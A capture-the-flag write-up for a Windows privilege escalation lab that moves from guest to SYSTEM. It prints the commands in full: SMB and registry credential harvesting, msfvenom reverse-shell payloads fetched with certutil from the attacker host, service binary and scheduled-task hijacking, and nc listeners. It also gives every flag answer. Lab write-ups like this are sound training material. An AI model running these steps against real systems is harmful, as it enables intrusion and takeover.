# Windows Jump

Use privilege escalation knowledge to jump from a guest user to SYSTEM.

## Task 1. Challenge

<img src="images/Windows_Jump_1.png" title="" alt="" width="830"/>

> **Info:** Start the Target machine and AttackBox above to begin the challenge.

A routine vulnerability scan flagged a Windows machine on the internal network; nothing alarming on the surface, just a standard workstation left behind after a round of layoffs. IT never cleaned it up properly. Your job is to find out how badly. Your objective is to escalate from guest access all the way through:

`guest`->`thmuser`->`notadmin`->`svcadmin`->`SYSTEM`

### Questions

What are the contents of `flag1.txt`?

> THM{5mb_cr3d5_1n_th3_5h4r3}

What are the contents of `flag2.txt`?

> THM{w1nl0g0n_cr3ds_3xp0s3d}

What are the contents of `flag3.txt`?

> THM{s3rv1c3_b1n4ry_h1j4ck3d}

What are the contents of `flag4.txt`?

> THM{t4sk_wr1t3_t0_SYST3M}

## Write-Up

### PrivEsc to thmuser

Firstly, scan with nmap: `sudo nmap -sS -A 10.49.139.175`

```
root@ip-10-49-69-87:~# sudo nmap -sS -A 10.49.139.175
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-12-23 11:13 UTC
Nmap scan report for ip-10-49-139-175.ap-south-1.compute.internal (10.49.139.175)
Host is up (0.00025s latency).
Not shown: 996 closed tcp ports (reset)
PORT     STATE SERVICE       VERSION
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds?
3389/tcp open  ms-wbt-server Microsoft Terminal Services
|_ssl-date: 2026-12-23T11:13:49+00:00; -1s from scanner time.
| ssl-cert: Subject: commonName=privesc
| Not valid before: 2026-12-22T11:04:57
|_Not valid after:  2027-06-23T11:04:57
| rdp-ntlm-info: 
|   Target_Name: PRIVESC
|   NetBIOS_Domain_Name: PRIVESC
|   NetBIOS_Computer_Name: PRIVESC
|   DNS_Domain_Name: privesc
|   DNS_Computer_Name: privesc
|   Product_Version: 10.0.17763
|_  System_Time: 2026-12-23T11:13:41+00:00
Device type: general purpose
Running: Microsoft Windows 2019
OS details: Microsoft Windows Server 2019
Network Distance: 1 hop
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-time: 
|   date: 2026-12-23T11:13:43
|_  start_date: N/A
|_clock-skew: mean: -1s, deviation: 0s, median: -1s
| smb2-security-mode: 
|   3:1:1: 
|_    Message signing enabled but not required

TRACEROUTE (using port 80/tcp)
HOP RTT     ADDRESS
1   0.26 ms ip-10-49-139-175.ap-south-1.compute.internal (10.49.139.175)

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 36.23 seconds
```

Damn. THM really release a valuable hint =)))

<img src="images/Windows_Jump_2.png" title="" alt="" width="684"/>

```txt
Enumerate the anonymous SMB share

Trace the first hop through the share: find readable files and inspect likely credential or flag data.
```

From the output of the nmap, it seem that port **445** is open. Therefore, first vector might be annonymous access to shared folder.

Check with: `smbmap -H 10.49.139.175`

```
root@ip-10-49-69-87:~# smbmap -H 10.49.139.175

    ________  ___      ___  _______   ___      ___       __         _______
   /"       )|"  \    /"  ||   _  "\ |"  \    /"  |     /""\       |   __ "\
  (:   \___/  \   \  //   |(. |_)  :) \   \  //   |    /    \      (. |__) :)
   \___  \    /\  \/.    ||:     \/   /\   \/.    |   /' /\  \     |:  ____/
    __/  \   |: \.        |(|  _  \  |: \.        |  //  __'  \    (|  /
   /" \   :) |.  \    /:  ||: |_)  :)|.  \    /:  | /   /  \   \  /|__/ \
  (_______/  |___|\__/|___|(_______/ |___|\__/|___|(___/    \___)(_______)
-----------------------------------------------------------------------------
SMBMap - Samba Share Enumerator v1.10.8 | Shawn Evans - ShawnDEvans@gmail.com
                     https://github.com/ShawnDEvans/smbmap

[*] Detected 1 hosts serving SMB
[*] Established 0 SMB connections(s) and 0 authenticated session(s)       
[*] Closed 0 connections                                   
```

My guess is correct. Next, list shared folders without password: `smbclient -L //10.49.139.175 -N`

```
| root@ip-10-49-69-87:~# smbclient -L //10.49.139.175 -N |  |
| --- | --- |
|  | Sharename       Type      Comment |
|  | ---------       ----      ------- |
|  | ADMIN$          Disk      Remote Admin |
|  | C$              Disk      Default share |
|  | IPC$            IPC       Remote IPC |
|  | Public          Disk      Public file share |
| SMB1 disabled -- no workgroup available |  |
```

Got it. Enumerate through each of Shares.

`ADMIN` and `C` require a higher permission. Access public/ and read the content:

```
root@ip-10-49-69-87:~# smbclient //10.49.139.175/Public -N
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Mon May 11 06:40:51 2026
  ..                                  D        0  Mon May 11 06:40:51 2026
  welcome.txt                         A      177  Mon May 11 06:40:50 2026

		7863807 blocks of size 4096. 3610074 blocks available
smb: \> get welcome.txt -
Welcome to CORP-NET.

New employee default credentials
================================
Username : thmuser
Password : Password1!

Please change your password after first login.
getting file \welcome.txt of size 177 as - (172.8 KiloBytes/sec) (average 172.9 KiloBytes/sec)
```

GOT IT

Use the credential `thmuser`:`Password1!` to login.

```
xfreerdp /u:thmuser /p:'Password1!' /v:10.49.139.175 /cert:ignore /dynamic-resolution
```


```
PS C:\Users\thmuser.PRIVESC> dir ../thmuser


    Directory: C:\Users\thmuser


Mode                LastWriteTime         Length Name
----                -------------         ------ ----
d-----        5/11/2026   6:41 AM                Desktop


PS C:\Users\thmuser.PRIVESC> dir ../thmuser/*/*


    Directory: C:\Users\thmuser\Desktop


Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-a----        5/11/2026   6:41 AM             27 flag1.txt


PS C:\Users\thmuser.PRIVESC> type ../thmuser/*/*
THM{5mb_cr3d5_1n_th3_5h4r3}
```

> THM{5mb_cr3d5_1n_th3_5h4r3}

### PrivEsc to notadmin

Open powershell and list user and current privilege:

```

PS C:\Users\thmuser.PRIVESC> dir ../


    Directory: C:\Users


Mode                LastWriteTime         Length Name
----                -------------         ------ ----
d-----        5/19/2026   7:18 AM                Administrator
d-----        5/11/2026   6:41 AM                notadmin
d-----       12/23/2026  11:05 AM                notadmin.PRIVESC
d-r---       12/12/2018   7:45 AM                Public
d-----        5/11/2026   6:41 AM                svcadmin
d-----        5/19/2026   7:26 AM                svcadmin.PRIVESC
d-----        5/11/2026   6:40 AM                thmuser
d-----       12/23/2026  11:42 AM                thmuser.PRIVESC

PS C:\Users\thmuser.PRIVESC> whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                    State
============================= ============================== ========
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set Disabled
```

Use **WinPEAS** to save time:

On attacke machine:

```
wget https://github.com/carlospolop/PEASS-ng/releases/latest/download/winPEASx64.exe
#  Setup a http server
python3 -m http.server 8000
```

Install it from target machinel:

```
certutil -urlcache -f http://10.49.69.87:8000/winPEASx64.exe winPEAS.exe
# Run it
.\winPEAS.exe
```

It is not worth noticing.

Let's examine the registry:

```
reg query "HKLM\Software\Microsoft\Windows NT\CurrentVersion\Winlogon"
```

```
PS C:\Users\thmuser.PRIVESC> reg query "HKLM\Software\Microsoft\Windows NT\CurrentVersion\Winlogon"

HKEY_LOCAL_MACHINE\Software\Microsoft\Windows NT\CurrentVersion\Winlogon
    AutoRestartShell    REG_DWORD    0x1
    Background    REG_SZ    0 0 0
    CachedLogonsCount    REG_SZ    10
    DebugServerCommand    REG_SZ    no
    DisableBackButton    REG_DWORD    0x1
    EnableSIHostIntegration    REG_DWORD    0x1
    ForceUnlockLogon    REG_DWORD    0x0
    LegalNoticeCaption    REG_SZ
    LegalNoticeText    REG_SZ
    PasswordExpiryWarning    REG_DWORD    0x5
    PowerdownAfterShutdown    REG_SZ    0
    PreCreateKnownFolders    REG_SZ    {A520A1A4-1780-4FF6-BD18-167343C5AF16}
    ReportBootOk    REG_SZ    1
    Shell    REG_SZ    explorer.exe
    ShellCritical    REG_DWORD    0x0
    ShellInfrastructure    REG_SZ    sihost.exe
    SiHostCritical    REG_DWORD    0x0
    SiHostReadyTimeOut    REG_DWORD    0x0
    SiHostRestartCountLimit    REG_DWORD    0x0
    SiHostRestartTimeGap    REG_DWORD    0x0
    Userinit    REG_SZ    C:\Windows\system32\userinit.exe,
    VMApplet    REG_SZ    SystemPropertiesPerformance.exe /pagefile
    WinStationsDisabled    REG_SZ    0
    scremoveoption    REG_SZ    0
    DisableCAD    REG_DWORD    0x1
    LastLogOffEndTimePerfCounter    REG_QWORD    0x42f622f30
    ShutdownFlags    REG_DWORD    0x80000027
    AutoAdminLogon    REG_SZ    1
    DefaultUserName    REG_SZ    notadmin
    DefaultPassword    REG_SZ    P@ssw0rd!
    AutoLogonSID    REG_SZ    S-1-5-21-1966530601-3185510712-10604624-1009
    LastUsedUsername    REG_SZ    notadmin

HKEY_LOCAL_MACHINE\Software\Microsoft\Windows NT\CurrentVersion\Winlogon\AlternateShells
HKEY_LOCAL_MACHINE\Software\Microsoft\Windows NT\CurrentVersion\Winlogon\GPExtensions
HKEY_LOCAL_MACHINE\Software\Microsoft\Windows NT\CurrentVersion\Winlogon\UserDefaults
HKEY_LOCAL_MACHINE\Software\Microsoft\Windows NT\CurrentVersion\Winlogon\AutoLogonChecked
HKEY_LOCAL_MACHINE\Software\Microsoft\Windows NT\CurrentVersion\Winlogon\VolatileUserMgrKey
```

GOT ITT

Credential of notadmin: `notadmin`:`P@ssw0rd!`

Use the credential for cmd under notadmin privilege:

```
runas /user:notadmin cmd.exe
```

Collect the flag:

```
C:\Windows\system32>   type C:\Users\notadmin\Desktop\flag2.txt
THM{w1nl0g0n_cr3ds_3xp0s3d}
```

> THM{w1nl0g0n_cr3ds_3xp0s3d}


### PrivEsc to svcadmin

The username of the user hints that this might be **Service Binary Hijacking**

Seek for svcadmin service:

```

C:\Windows\system32>wmic service get Name,DisplayName,StartName | findstr /i svcadmin
THM Background Service                                                              THMSvc                                    .\svcadmin
```

Check full working path of that service:

```
C:\Windows\system32>sc qc THMSvc
[SC] QueryServiceConfig SUCCESS

SERVICE_NAME: THMSvc
        TYPE               : 10  WIN32_OWN_PROCESS
        START_TYPE         : 3   DEMAND_START
        ERROR_CONTROL      : 1   NORMAL
        BINARY_PATH_NAME   : C:\Windows\THMSVC\svc.exe
        LOAD_ORDER_GROUP   :
        TAG                : 0
        DISPLAY_NAME       : THM Background Service
        DEPENDENCIES       :
        SERVICE_START_NAME : .\svcadmin
```

We if we have write permission for the folder containing that binary:

```
C:\Windows\system32>  icacls C:\Windows\THMSvc
C:\Windows\THMSvc PRIVESC\notadmin:(OI)(CI)(F)
                  BUILTIN\Administrators:(OI)(CI)(F)
                  NT AUTHORITY\SYSTEM:(OI)(CI)(F)
```

Yarsh! Current user (notadmin) has **(F)**

Craft the payload for reverse shell:

```
msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.48.110.46 LPORT=4444 -f exe -o svc.exe
python3 -m http.server 8000
```

```
root@ip-10-48-110-46:~# msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.48.110.46 LPORT=4444 -f exe -o svc.exe
[-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload
[-] No arch selected, selecting arch: x64 from the payload
No encoder specified, outputting raw payload
Payload size: 460 bytes
Final size of exe file: 7680 bytes
Saved as: svc.exe
root@ip-10-48-110-46:~# python3 -m http.server 8000
Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...
```

On the target machine, download the payload and overide the original with it.

```
certutil -urlcache -split -f http://10.48.110.46:8000/svc.exe C:\Windows\THMSvc\svc.exe
```

On the attack machine, listen on a specific port: `nc -lvnp 4444`. Back to the target, trigger the payload by:

```
sc start THMSvc
```

```
root@ip-10-48-110-46:~# nc -lvnp 4444
Listening on 0.0.0.0 4444
Connection received on 10.48.144.152 50031
Microsoft Windows [Version 10.0.17763.1821]
(c) 2018 Microsoft Corporation. All rights reserved.

C:\Windows\system32>type C:\Users\svcadmin\Desktop\flag3.txt
type C:\Users\svcadmin\Desktop\flag3.txt
THM{s3rv1c3_b1n4ry_h1j4ck3d}
```

GOT ITTT

> THM{s3rv1c3_b1n4ry_h1j4ck3d}

### PrivEsc to SYSTEM

Let's explore **Scheduled Task** with `dir C:\Windows\Tasks\`

```
C:\Windows\system32>dir C:\Windows\Tasks\
dir C:\Windows\Tasks\
 Volume in drive C has no label.
 Volume Serial Number is A8A4-C362

 Directory of C:\Windows\Tasks

05/11/2026  06:42 AM    <DIR>          .
05/11/2026  06:42 AM    <DIR>          ..
05/11/2026  06:41 AM                41 cleanup.bat
               1 File(s)             41 bytes
               2 Dir(s)  14,607,081,472 bytes free
```

Check permission of the batch file with `icacls C:\Windows\Tasks\cleanup.bat`

```
C:\Windows\system32>icacls C:\Windows\Tasks\cleanup.bat
icacls C:\Windows\Tasks\cleanup.bat
C:\Windows\Tasks\cleanup.bat BUILTIN\Users:(I)(RX)
                             PRIVESC\svcadmin:(I)(M)
                             BUILTIN\Administrators:(I)(F)
                             NT AUTHORITY\SYSTEM:(I)(F)

Successfully processed 1 files; Failed processing 0 files
```

*svcadmin had **(M)***

Make another payload:

```
msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.48.110.46 LPORT=1337 -f exe -o shell.exe
```

*(Remember listen on a port on attack machine with `nc -lvnp 1337`)*

On target machine, download the payload:

```
certutil -urlcache -split -f http://10.48.110.46:8000/shell.exe C:\Windows\Tasks\shell.exe
```

Override `cleanup.bat` with `shell.exe`:

```
echo C:\Windows\Tasks\shell.exe > C:\Windows\Tasks\cleanup.bat
```

```
C:\Windows\system32>whoami
whoami
nt authority\system
```

BINGOOOO

Read the flag:

<img src="images/Windows_Jump_3.png" title="" alt="" width="518"/>

> THM{t4sk_wr1t3_t0_SYST3M}

YARSHHH

---

8:25 PM, 23/12/2026 * Thv0n9K1nG